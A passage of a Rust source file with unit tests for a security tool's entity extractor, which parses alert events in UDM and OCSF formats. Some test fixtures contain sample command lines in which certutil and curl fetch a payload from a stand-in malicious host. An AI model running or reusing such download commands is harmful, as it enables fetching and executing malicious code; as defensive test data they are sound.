            if let Some(host) = src_host {
                return Some(format!("{}@{}", u, host));
            }
            if let Some(ip) = src_ip {
                return Some(format!("{}@{}", u, ip));
            }
            // Just user
            return Some(u.clone());
        }

        // Host flow (src → dest)
        if let (Some(src), Some(dest)) = (src_host, dest_host) {
            if src != dest {
                return Some(format!("{} → {}", src, dest));
            }
            return Some(src.clone());
        }

        // IP flow (src → dest)
        if let (Some(src), Some(dest)) = (src_ip, dest_ip) {
            if src != dest {
                return Some(format!("{} → {}", src, dest));
            }
            return Some(src.clone());
        }

        // Single host or IP
        if let Some(host) = src_host.or(dest_host) {
            return Some(host.clone());
        }
        if let Some(ip) = src_ip.or(dest_ip) {
            return Some(ip.clone());
        }

        None
    }

    /// Extract common UDM fields from matched events
    fn extract_udm_fields(
        &self,
        events: &serde_json::Value,
    ) -> std::collections::HashMap<String, String> {
        let mut fields = std::collections::HashMap::new();

        // Title concepts → candidate keys, in priority order. Legacy rows carry
        // the flat UDM names; OCSF rows carry dotted paths (flat promoted keys
        // or nested objects). Identity is class-dependent: Authentication puts
        // the account in `user.*`, every other class in `actor.user.*`; IdP and
        // cloud audit rows often carry only an email or a uid.
        const CONCEPTS: &[(&str, &[&str])] = &[
            (
                "user",
                &[
                    "user",
                    "src_user",
                    "actor.user.name",
                    "user.name",
                    "actor.user.email_addr",
                    "user.email_addr",
                    "actor.user.uid",
                    "user.uid",
                ],
            ),
            ("src_host", &["src_host", "device.hostname", "src_endpoint.hostname"]),
            ("dest_host", &["dest_host", "dst_endpoint.hostname"]),
            ("src_ip", &["src_ip", "src_endpoint.ip", "device.ip"]),
            ("dest_ip", &["dest_ip", "dst_endpoint.ip"]),
        ];

        fn lookup<'a>(
            map: &'a serde_json::Map<String, serde_json::Value>,
            path: &str,
        ) -> Option<&'a serde_json::Value> {
            if let Some(v) = map.get(path) {
                return Some(v);
            }
            let (head, rest) = path.split_once('.')?;
            match map.get(head)? {
                serde_json::Value::Object(child) => lookup(child, rest),
                _ => None,
            }
        }

        // Process array or single event
        let events_to_check: Vec<&serde_json::Value> = match events {
            serde_json::Value::Array(arr) => arr.iter().collect(),
            serde_json::Value::Object(_) => vec![events],
            _ => vec![],
        };

        'concept: for (concept, keys) in CONCEPTS {
            for key in *keys {
                for event in &events_to_check {
                    let serde_json::Value::Object(map) = event else {
                        continue;
                    };
                    if let Some(s) = lookup(map, key).and_then(|v| self.value_to_string(v)) {
                        if !s.is_empty() && s != "-" && s.to_lowercase() != "null" {
                            fields.insert((*concept).to_string(), s);
                            continue 'concept;
                        }
                    }
                }
            }
        }

        fields
    }

    /// Convert JSON value to string if appropriate
    fn value_to_string(&self, val: &serde_json::Value) -> Option<String> {
        match val {
            serde_json::Value::String(s) => Some(s.clone()),
            serde_json::Value::Number(n) => Some(n.to_string()),
            _ => None,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_extract_ip() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "src_ip": "203.0.113.1",
            "dest_ip": "8.8.8.8"
        });
        let entities = extractor.extract_from_events(&events);
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "ip" && e.value == "203.0.113.1"));
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "ip" && e.value == "8.8.8.8"));
    }

    #[test]
    fn test_extract_user() {
        // NAN-5271: an unset profile now means OCSF; this asserts the UDM shape.
        let _udm = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Udm);
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "john.doe",
            "src_user": "admin"
        });
        let entities = extractor.extract_from_events(&events);
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "john.doe"));
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "admin"));
    }

    #[test]
    fn test_extract_hash() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "file_hash": "d41d8cd98f00b204e9800998ecf8427e"
        });
        let entities = extractor.extract_from_events(&events);
        assert!(entities.iter().any(|e| e.entity_type == "hash"));
    }

    #[test]
    fn test_skip_private_ips() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "message": "Connection from 192.168.1.1 to 8.8.4.4"
        });
        let entities = extractor.extract_from_events(&events);
        // Should extract 8.8.4.4 but not 192.168.1.1
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "ip" && e.value == "8.8.4.4"));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "ip" && e.value == "192.168.1.1"));
    }

    #[test]
    fn test_skip_numeric_hosts() {
        // NAN-5271: an unset profile now means OCSF; this asserts the UDM shape.
        let _udm = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Udm);
        let extractor = EntityExtractor::new();
        // Only src_host/dest_host are UDM host fields
        let events = serde_json::json!({
            "src_host": "1",
            "dest_host": "WS-001"
        });
        let entities = extractor.extract_from_events(&events);
        // Should NOT extract numeric-only values as hosts
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "host" && e.value == "1"));
        // Should extract valid hostname
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "host" && e.value == "WS-001"));
    }

    #[test]
    fn test_skip_numeric_users() {
        // NAN-5271: an unset profile now means OCSF; this asserts the UDM shape.
        let _udm = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Udm);
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "admin",
            "src_user": "john.doe"
        });
        let entities = extractor.extract_from_events(&events);
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "admin"));
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "john.doe"));
    }

    #[test]
    fn test_skip_placeholder_values() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "src_host": "unknown",
            "user": "system",
            "dest_host": "none"
        });
        let entities = extractor.extract_from_events(&events);
        // Should NOT extract placeholder values
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "host" && e.value.to_lowercase() == "unknown"));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value.to_lowercase() == "system"));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "host" && e.value.to_lowercase() == "none"));
    }

    #[test]
    fn test_reject_non_user_fields() {
        // NAN-5271: an unset profile now means OCSF; this asserts the UDM shape.
        let _udm = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Udm);
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "jsmith",
            "user_domain": "CORP",
            "user_id": "S-1-5-21-3342417413-3922",
            "user_type": "User",
            "http_user_agent": "Mozilla/5.0",
            "user_name": "jsmith@corp.local"
        });
        let entities = extractor.extract_from_events(&events);
        // Should extract actual usernames
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "jsmith"));
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "jsmith@corp.local"));
        // Should NOT extract domain, SID, type, or user agent as users
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "CORP"));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value.starts_with("S-1-")));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value == "User"));
        assert!(!entities
            .iter()
            .any(|e| e.entity_type == "user" && e.value.contains("Mozilla")));
    }

    #[test]
    fn test_reject_sids_and_machine_accounts() {
        let extractor = EntityExtractor::new();
        assert!(!extractor.looks_like_username("S-1-5-21-3342417413-3922"));
        assert!(!extractor.looks_like_username("S-1-5-21-7147780108-3462"));
        assert!(!extractor.looks_like_username("WORKSTATION$"));
        assert!(!extractor.looks_like_username("DC01$"));
        assert!(!extractor.looks_like_username("anonymous logon"));

        assert!(extractor.looks_like_username("jsmith"));
        assert!(extractor.looks_like_username("jsmith@corp.local"));
        assert!(extractor.looks_like_username("CORP\\jsmith"));
    }

    #[test]
    fn test_process_field_specificity() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "process_name": "certutil.exe",
            "command_line": "certutil.exe -urlcache -split -f http://malware.com/payload.exe",
            "process_id": "13355",
            "process_path": "C:\\Windows\\System32\\certutil.exe",
            "process_hash": "B0C1D2E3F4A5B6C7D8E9F0A1B2C3D4E5",
            "process_guid": "abc123",
            "parent_process_name": "explorer.exe",
            "parent_process_id": "9999",
            "parent_process_path": "C:\\Windows\\explorer.exe"
        });
        let entities = extractor.extract_from_events(&events);

        // Should extract actual process names from UDM fields
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value == "certutil.exe"),
            "Should extract process_name"
        );
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value == "explorer.exe"),
            "Should extract parent_process_name"
        );
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value.contains("certutil.exe -urlcache")),
            "Should extract process (command line)"
        );

        // Should extract paths as file entities
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "file" && e.value.contains("certutil.exe")),
            "Should extract process_path as file"
        );
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "file" && e.value.contains("explorer.exe")),
            "Should extract parent_process_path as file"
        );

        // Should NOT extract junk from non-name process_* fields
        assert!(
            !entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value == "13355"),
            "Should not extract process_id as process"
        );
        assert!(
            !entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value == "9999"),
            "Should not extract parent_process_id as process"
        );
        assert!(
            !entities
                .iter()
                .any(|e| e.entity_type == "process" && e.value == "abc123"),
            "Should not extract process_guid as process"
        );
    }

    #[test]
    fn test_process_rejects_metadata_values() {
        let extractor = EntityExtractor::new();
        assert!(!extractor.looks_like_process("13355")); // PID
        assert!(!extractor.looks_like_process("2026-02-12 22:54:25.007080000")); // Timestamp
        assert!(!extractor.looks_like_process("High")); // Integrity/severity
        assert!(!extractor.looks_like_process("System")); // System account
        assert!(!extractor.looks_like_process("TokenElevationTypeFull")); // Token metadata
        assert!(!extractor.looks_like_process("B0C1D2E3F4A5B6C7D8E9F0A1B2C3D4E5")); // Hash
        assert!(!extractor.looks_like_process("%%1936")); // Windows privilege ID

        assert!(extractor.looks_like_process("cmd.exe"));
        assert!(extractor.looks_like_process("powershell.exe"));
        assert!(extractor.looks_like_process("certutil.exe -urlcache -split -f http://x.com/p.exe"));
        assert!(extractor.looks_like_process("csrss.exe"));
    }

    #[test]
    fn test_title_suffix_ocsf_flat_and_nested() {
        let extractor = EntityExtractor::new();
        // Process event: actor + reporting device (flat promoted keys).
        let process = serde_json::json!({
            "actor.user.name": "jdoe",
            "device.hostname": "WS-042"
        });
        assert_eq!(extractor.build_title_suffix(&process), Some("jdoe@WS-042".to_string()));
        // Authentication event: account in user.name, nested objects.
        let auth = serde_json::json!({
            "user": {"name": "svc_sql"},
            "src_endpoint": {"ip": "10.0.0.9"}
        });
        assert_eq!(extractor.build_title_suffix(&auth), Some("svc_sql@10.0.0.9".to_string()));
        // IdP row with only an email.
        let idp = serde_json::json!({"actor.user.email_addr": "a@example.com"});
        assert_eq!(extractor.build_title_suffix(&idp), Some("a@example.com".to_string()));
        // Network flow on OCSF endpoints.
        let net = serde_json::json!({"src_endpoint.ip": "10.1.1.1", "dst_endpoint.ip": "10.2.2.2"});
        assert_eq!(extractor.build_title_suffix(&net), Some("10.1.1.1 → 10.2.2.2".to_string()));
    }

    #[test]
    fn test_title_suffix_user_and_host() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "admin",
            "src_host": "WS-001"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("admin@WS-001".to_string()));
    }

    #[test]
    fn test_title_suffix_user_and_ip() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "john.doe",
            "src_ip": "192.168.1.50"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("john.doe@192.168.1.50".to_string()));
    }

    #[test]
    fn test_title_suffix_host_flow() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "src_host": "WORKSTATION-1",
            "dest_host": "DC-01"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("WORKSTATION-1 → DC-01".to_string()));
    }

    #[test]
    fn test_title_suffix_ip_flow() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "src_ip": "192.168.1.50",
            "dest_ip": "10.0.0.5"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("192.168.1.50 → 10.0.0.5".to_string()));
    }

    #[test]
    fn test_title_suffix_user_only() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "user": "svc_backup"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("svc_backup".to_string()));
    }

    #[test]
    fn test_title_suffix_single_host() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({
            "src_host": "SERVER-01"
        });
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("SERVER-01".to_string()));
    }

    #[test]
    fn test_title_suffix_empty_events() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!({});
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, None);
    }

    #[test]
    fn test_title_suffix_from_array() {
        let extractor = EntityExtractor::new();
        let events = serde_json::json!([
            { "user": "admin", "src_host": "WS-001" },
            { "user": "admin", "src_host": "WS-002" }
        ]);
        // Should use first event's values
        let suffix = extractor.build_title_suffix(&events);
        assert_eq!(suffix, Some("admin@WS-001".to_string()));
    }

    #[test]
    fn test_ocsf_nested_cloudflare_event_extracts_user_ipv6_and_skips_32hex_ids() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();
        let event = serde_json::json!({
            "class_uid": 6003,
            "metadata": {
                "uid": "a1b2c3d4e5f67890a1b2c3d4e5f67890",
                "log_source": "cf_audit"
            },
            "actor": {
                "user": {
                    "name": "dan@nano.rs",
                    "email_addr": "dan@nano.rs",
                    "uid": "b92d4a701234567890abcdef12345678"
                }
            },
            "src_endpoint": {
                "ip": "2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c"
            },
            "unmapped": {
                "account_tag": "0123456789abcdef0123456789abcdef",
                "store_id": "fedcba9876543210fedcba9876543210",
                "owner": { "id": "11223344556677889900aabbccddeeff" },
                "resource": { "id": "ffeeddccbbaa00998877665544332211", "type": "secrets_store.secrets" }
            },
            "raw_data": "{\"request\":{\"uid\":\"99887766554433221100ffeeddccbbaa\"},\"account_tag\":\"0123456789abcdef0123456789abcdef\"}"
        });

        let entities = extractor.extract_from_events(&event);

        // Email-shaped cloud/SaaS username MUST be extracted as `user`.
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "user" && e.value == "dan@nano.rs"),
            "expected user=dan@nano.rs, got: {entities:?}"
        );
        // Global IPv6 from nested `src_endpoint.ip` MUST be extracted as `ip`.
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "ip" && e.value == "2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c"),
            "expected IPv6 ip entity, got: {entities:?}"
        );
        // NONE of the 32-hex Cloudflare IDs or raw_data blobs may become `hash` entities!
        assert!(
            !entities.iter().any(|e| e.entity_type == "hash"),
            "32-hex cloud/SaaS IDs must NOT be misclassified as MD5 hashes: {entities:?}"
        );
        // Primary entity MUST be `user: dan@nano.rs` (not a bogus 32-hex hash).
        let primary = extractor.get_primary_entity(&entities).expect("primary entity");
        assert_eq!(primary.entity_type, "user");
        assert_eq!(primary.value, "dan@nano.rs");
        // Grouping key for user MUST resolve cleanly.
        assert_eq!(
            extractor.extract_grouping_key(&event, "user"),
            Some("dan@nano.rs".to_string())
        );
        assert_eq!(
            extractor.extract_grouping_key(&event, "ip"),
            Some("2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c".to_string())
        );
    }

    #[test]
    fn test_ocsf_nested_paths_extract_host_process_file_hash_and_domain() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();
        let sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855";
        let md5 = "d41d8cd98f00b204e9800998ecf8427e";
        let event = serde_json::json!({
            "device": { "hostname": "ws-fin-01.corp" },
            "user": { "name": "alice@corp.io" },
            "dst_endpoint": { "ip": "2001:4860:4860::8888" },
            "process": {
                "name": "curl",
                "cmd_line": "curl https://evil.example/payload.sh"
            },
            "file": {
                "path": "/tmp/payload.sh",
                "hashes": { "sha256": sha256, "md5": md5 }
            },
            "http_request": {
                "url": {
                    "hostname": "evil.example",
                    "url_string": "https://evil.example/payload.sh"
                }
            }
        });

        let entities = extractor.extract_from_events(&event);
        let has = |t: &str, v: &str| entities.iter().any(|e| e.entity_type == t && e.value == v);
        assert!(has("host", "ws-fin-01.corp"), "{entities:?}");
        assert!(has("user", "alice@corp.io"), "{entities:?}");
        assert!(has("ip", "2001:4860:4860::8888"), "{entities:?}");
        assert!(has("process", "curl"), "{entities:?}");
        assert!(has("file", "/tmp/payload.sh"), "{entities:?}");
        assert!(has("hash", sha256), "{entities:?}");
        assert!(has("hash", md5), "{entities:?}");
        assert!(has("domain", "evil.example"), "{entities:?}");
        assert!(has("url", "https://evil.example/payload.sh"), "{entities:?}");
    }

    #[test]
    fn test_ipv6_private_and_global_handling() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();
        // Free-text scanning skips link-local, loopback, ULA private IPv6 and timestamps,
        // while extracting global IPv6.
        let msg = serde_json::json!({
            "message": "13:02:15 connect from ::1 fe80::1 fd12:3456:789a::1 to 2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c"
        });
        let entities = extractor.extract_from_events(&msg);
        assert!(entities
            .iter()
            .any(|e| e.entity_type == "ip" && e.value == "2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c"));
        assert!(!entities.iter().any(|e| e.entity_type == "ip" && e.value == "::1"));
        assert!(!entities.iter().any(|e| e.entity_type == "ip" && e.value == "fe80::1"));
        assert!(!entities.iter().any(|e| e.entity_type == "ip" && e.value == "fd12:3456:789a::1"));
    }

    #[test]
    fn test_extract_grouping_key_user_falls_back_to_email() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();
        // Event with no OCSF user field, only a sender email address.
        let email_only = serde_json::json!({
            "sender": "dan@nano.rs"
        });
        assert_eq!(
            extractor.extract_grouping_key(&email_only, "user"),
            Some("dan@nano.rs".to_string())
        );

        // When both a user and a different email exist, `user` wins over `email`.
        let both = serde_json::json!({
            "sender": "noreply@vendor.example",
            "actor": { "user": { "name": "dan@nano.rs" } }
        });
        assert_eq!(
            extractor.extract_grouping_key(&both, "user"),
            Some("dan@nano.rs".to_string())
        );
    }

    #[test]
    fn test_uid_entities_rank_after_human_readable_user_and_host() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();
        // Alphabetically `device` < `src_endpoint`, so `device.uid` is visited BEFORE
        // `src_endpoint.hostname` — human-readable hostname MUST still win!
        let host_ev = serde_json::json!({
            "device": { "uid": "dev-uuid-1234" },
            "src_endpoint": { "hostname": "edge-gw-01" }
        });
        let host_entities = extractor.extract_from_events(&host_ev);
        assert_eq!(
            extractor.get_primary_entity(&host_entities),
            Some(ExtractedEntity {
                entity_type: "host".to_string(),
                value: "edge-gw-01".to_string()
            })
        );
        assert_eq!(
            extractor.extract_grouping_key(&host_ev, "host"),
            Some("edge-gw-01".to_string())
        );

        // Alphabetically `actor` < `user`, so `actor.user.uid` is visited BEFORE
        // `user.name` — human-readable username MUST still win!
        let user_ev = serde_json::json!({
            "actor": { "user": { "uid": "user-uuid-9999" } },
            "user": { "name": "alice@corp.io" }
        });
        assert_eq!(
            extractor.extract_grouping_key(&user_ev, "user"),
            Some("alice@corp.io".to_string())
        );
    }

    #[test]
    fn test_ipv6_canonicalization_trailing_punctuation_global_unicast_and_compat_96() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();

        // Structured IPv6 field canonicalizes to RFC 5952 lowercase compressed form.
        let structured = serde_json::json!({
            "src_endpoint": { "ip": "2605:D580:0000:0000::0001" }
        });
        let entities = extractor.extract_from_events(&structured);
        assert!(
            entities
                .iter()
                .any(|e| e.entity_type == "ip" && e.value == "2605:d580::1"),
            "expected RFC 5952 canonical IPv6, got {entities:?}"
        );

        // Free-text IPv6: trims trailing `.` and single `:` (preserving `::`), accepts
        // global unicast & public IPv4-mapped `::ffff:8.8.8.8`, and rejects doc range
        // `2001:db8::1`, non-global hex/colon artifacts (`12:34::56`, `100::1`), private
        // IPv4-mapped (`::ffff:10.0.0.1`), and deprecated `::/96` (`::10.0.0.1`, `::127.0.0.1`).
        let msg = serde_json::json!({
            "message": "from 2605:D580:140C:23EC:BF28:5DAF:2BF8:DC3C. next 2001:4860:4860::8888: ok prefix 2001:4860:: mapped ::ffff:8.8.8.8 ignore 2001:db8::1 12:34::56 100::1 ::ffff:10.0.0.1 ::10.0.0.1 ::127.0.0.1 ::192.168.1.1"
        });
        let msg_entities = extractor.extract_from_events(&msg);
        let ips: Vec<&str> = msg_entities
            .iter()
            .filter(|e| e.entity_type == "ip")
            .map(|e| e.value.as_str())
            .collect();
        assert!(ips.contains(&"2605:d580:140c:23ec:bf28:5daf:2bf8:dc3c"), "{ips:?}");
        assert!(ips.contains(&"2001:4860:4860::8888"), "{ips:?}");
        assert!(ips.contains(&"2001:4860::"), "{ips:?}");
        assert!(ips.contains(&"::ffff:8.8.8.8"), "{ips:?}");
        for rejected in [
            "2001:db8::1",
            "12:34::56",
            "100::1",
            "::ffff:10.0.0.1",
            "::10.0.0.1",
            "::127.0.0.1",
            "::192.168.1.1",
        ] {
            assert!(!ips.contains(&rejected), "non-public IPv6 `{rejected}` must be skipped: {ips:?}");
        }
        assert!(extractor.is_private_ip("::10.0.0.1"));
        assert!(extractor.is_private_ip("::127.0.0.1"));
        assert!(extractor.is_private_ip("::192.168.1.1"));
    }

    #[test]
    fn test_deeply_nested_json_respects_max_depth_guard() {
        let _ocsf = crate::schema::pin_active_schema_for_test(crate::schema::SchemaId::Ocsf);
        let extractor = EntityExtractor::new();

        // Build 80-level nested JSON (well above MAX_ENTITY_JSON_DEPTH = 32).
        let mut deep = serde_json::json!({ "name": "dan@nano.rs" });
        for _ in 0..80 {
            deep = serde_json::json!({ "nested": deep });
        }
        // Must terminate safely without stack overflow in both extractor and dotted lookup.
        let _ = extractor.extract_from_events(&deep);
        let mut out = Vec::new();
        lookup_dotted_strings(&deep, "nested.nested.name", &mut out);
        assert!(out.is_empty());
    }
}
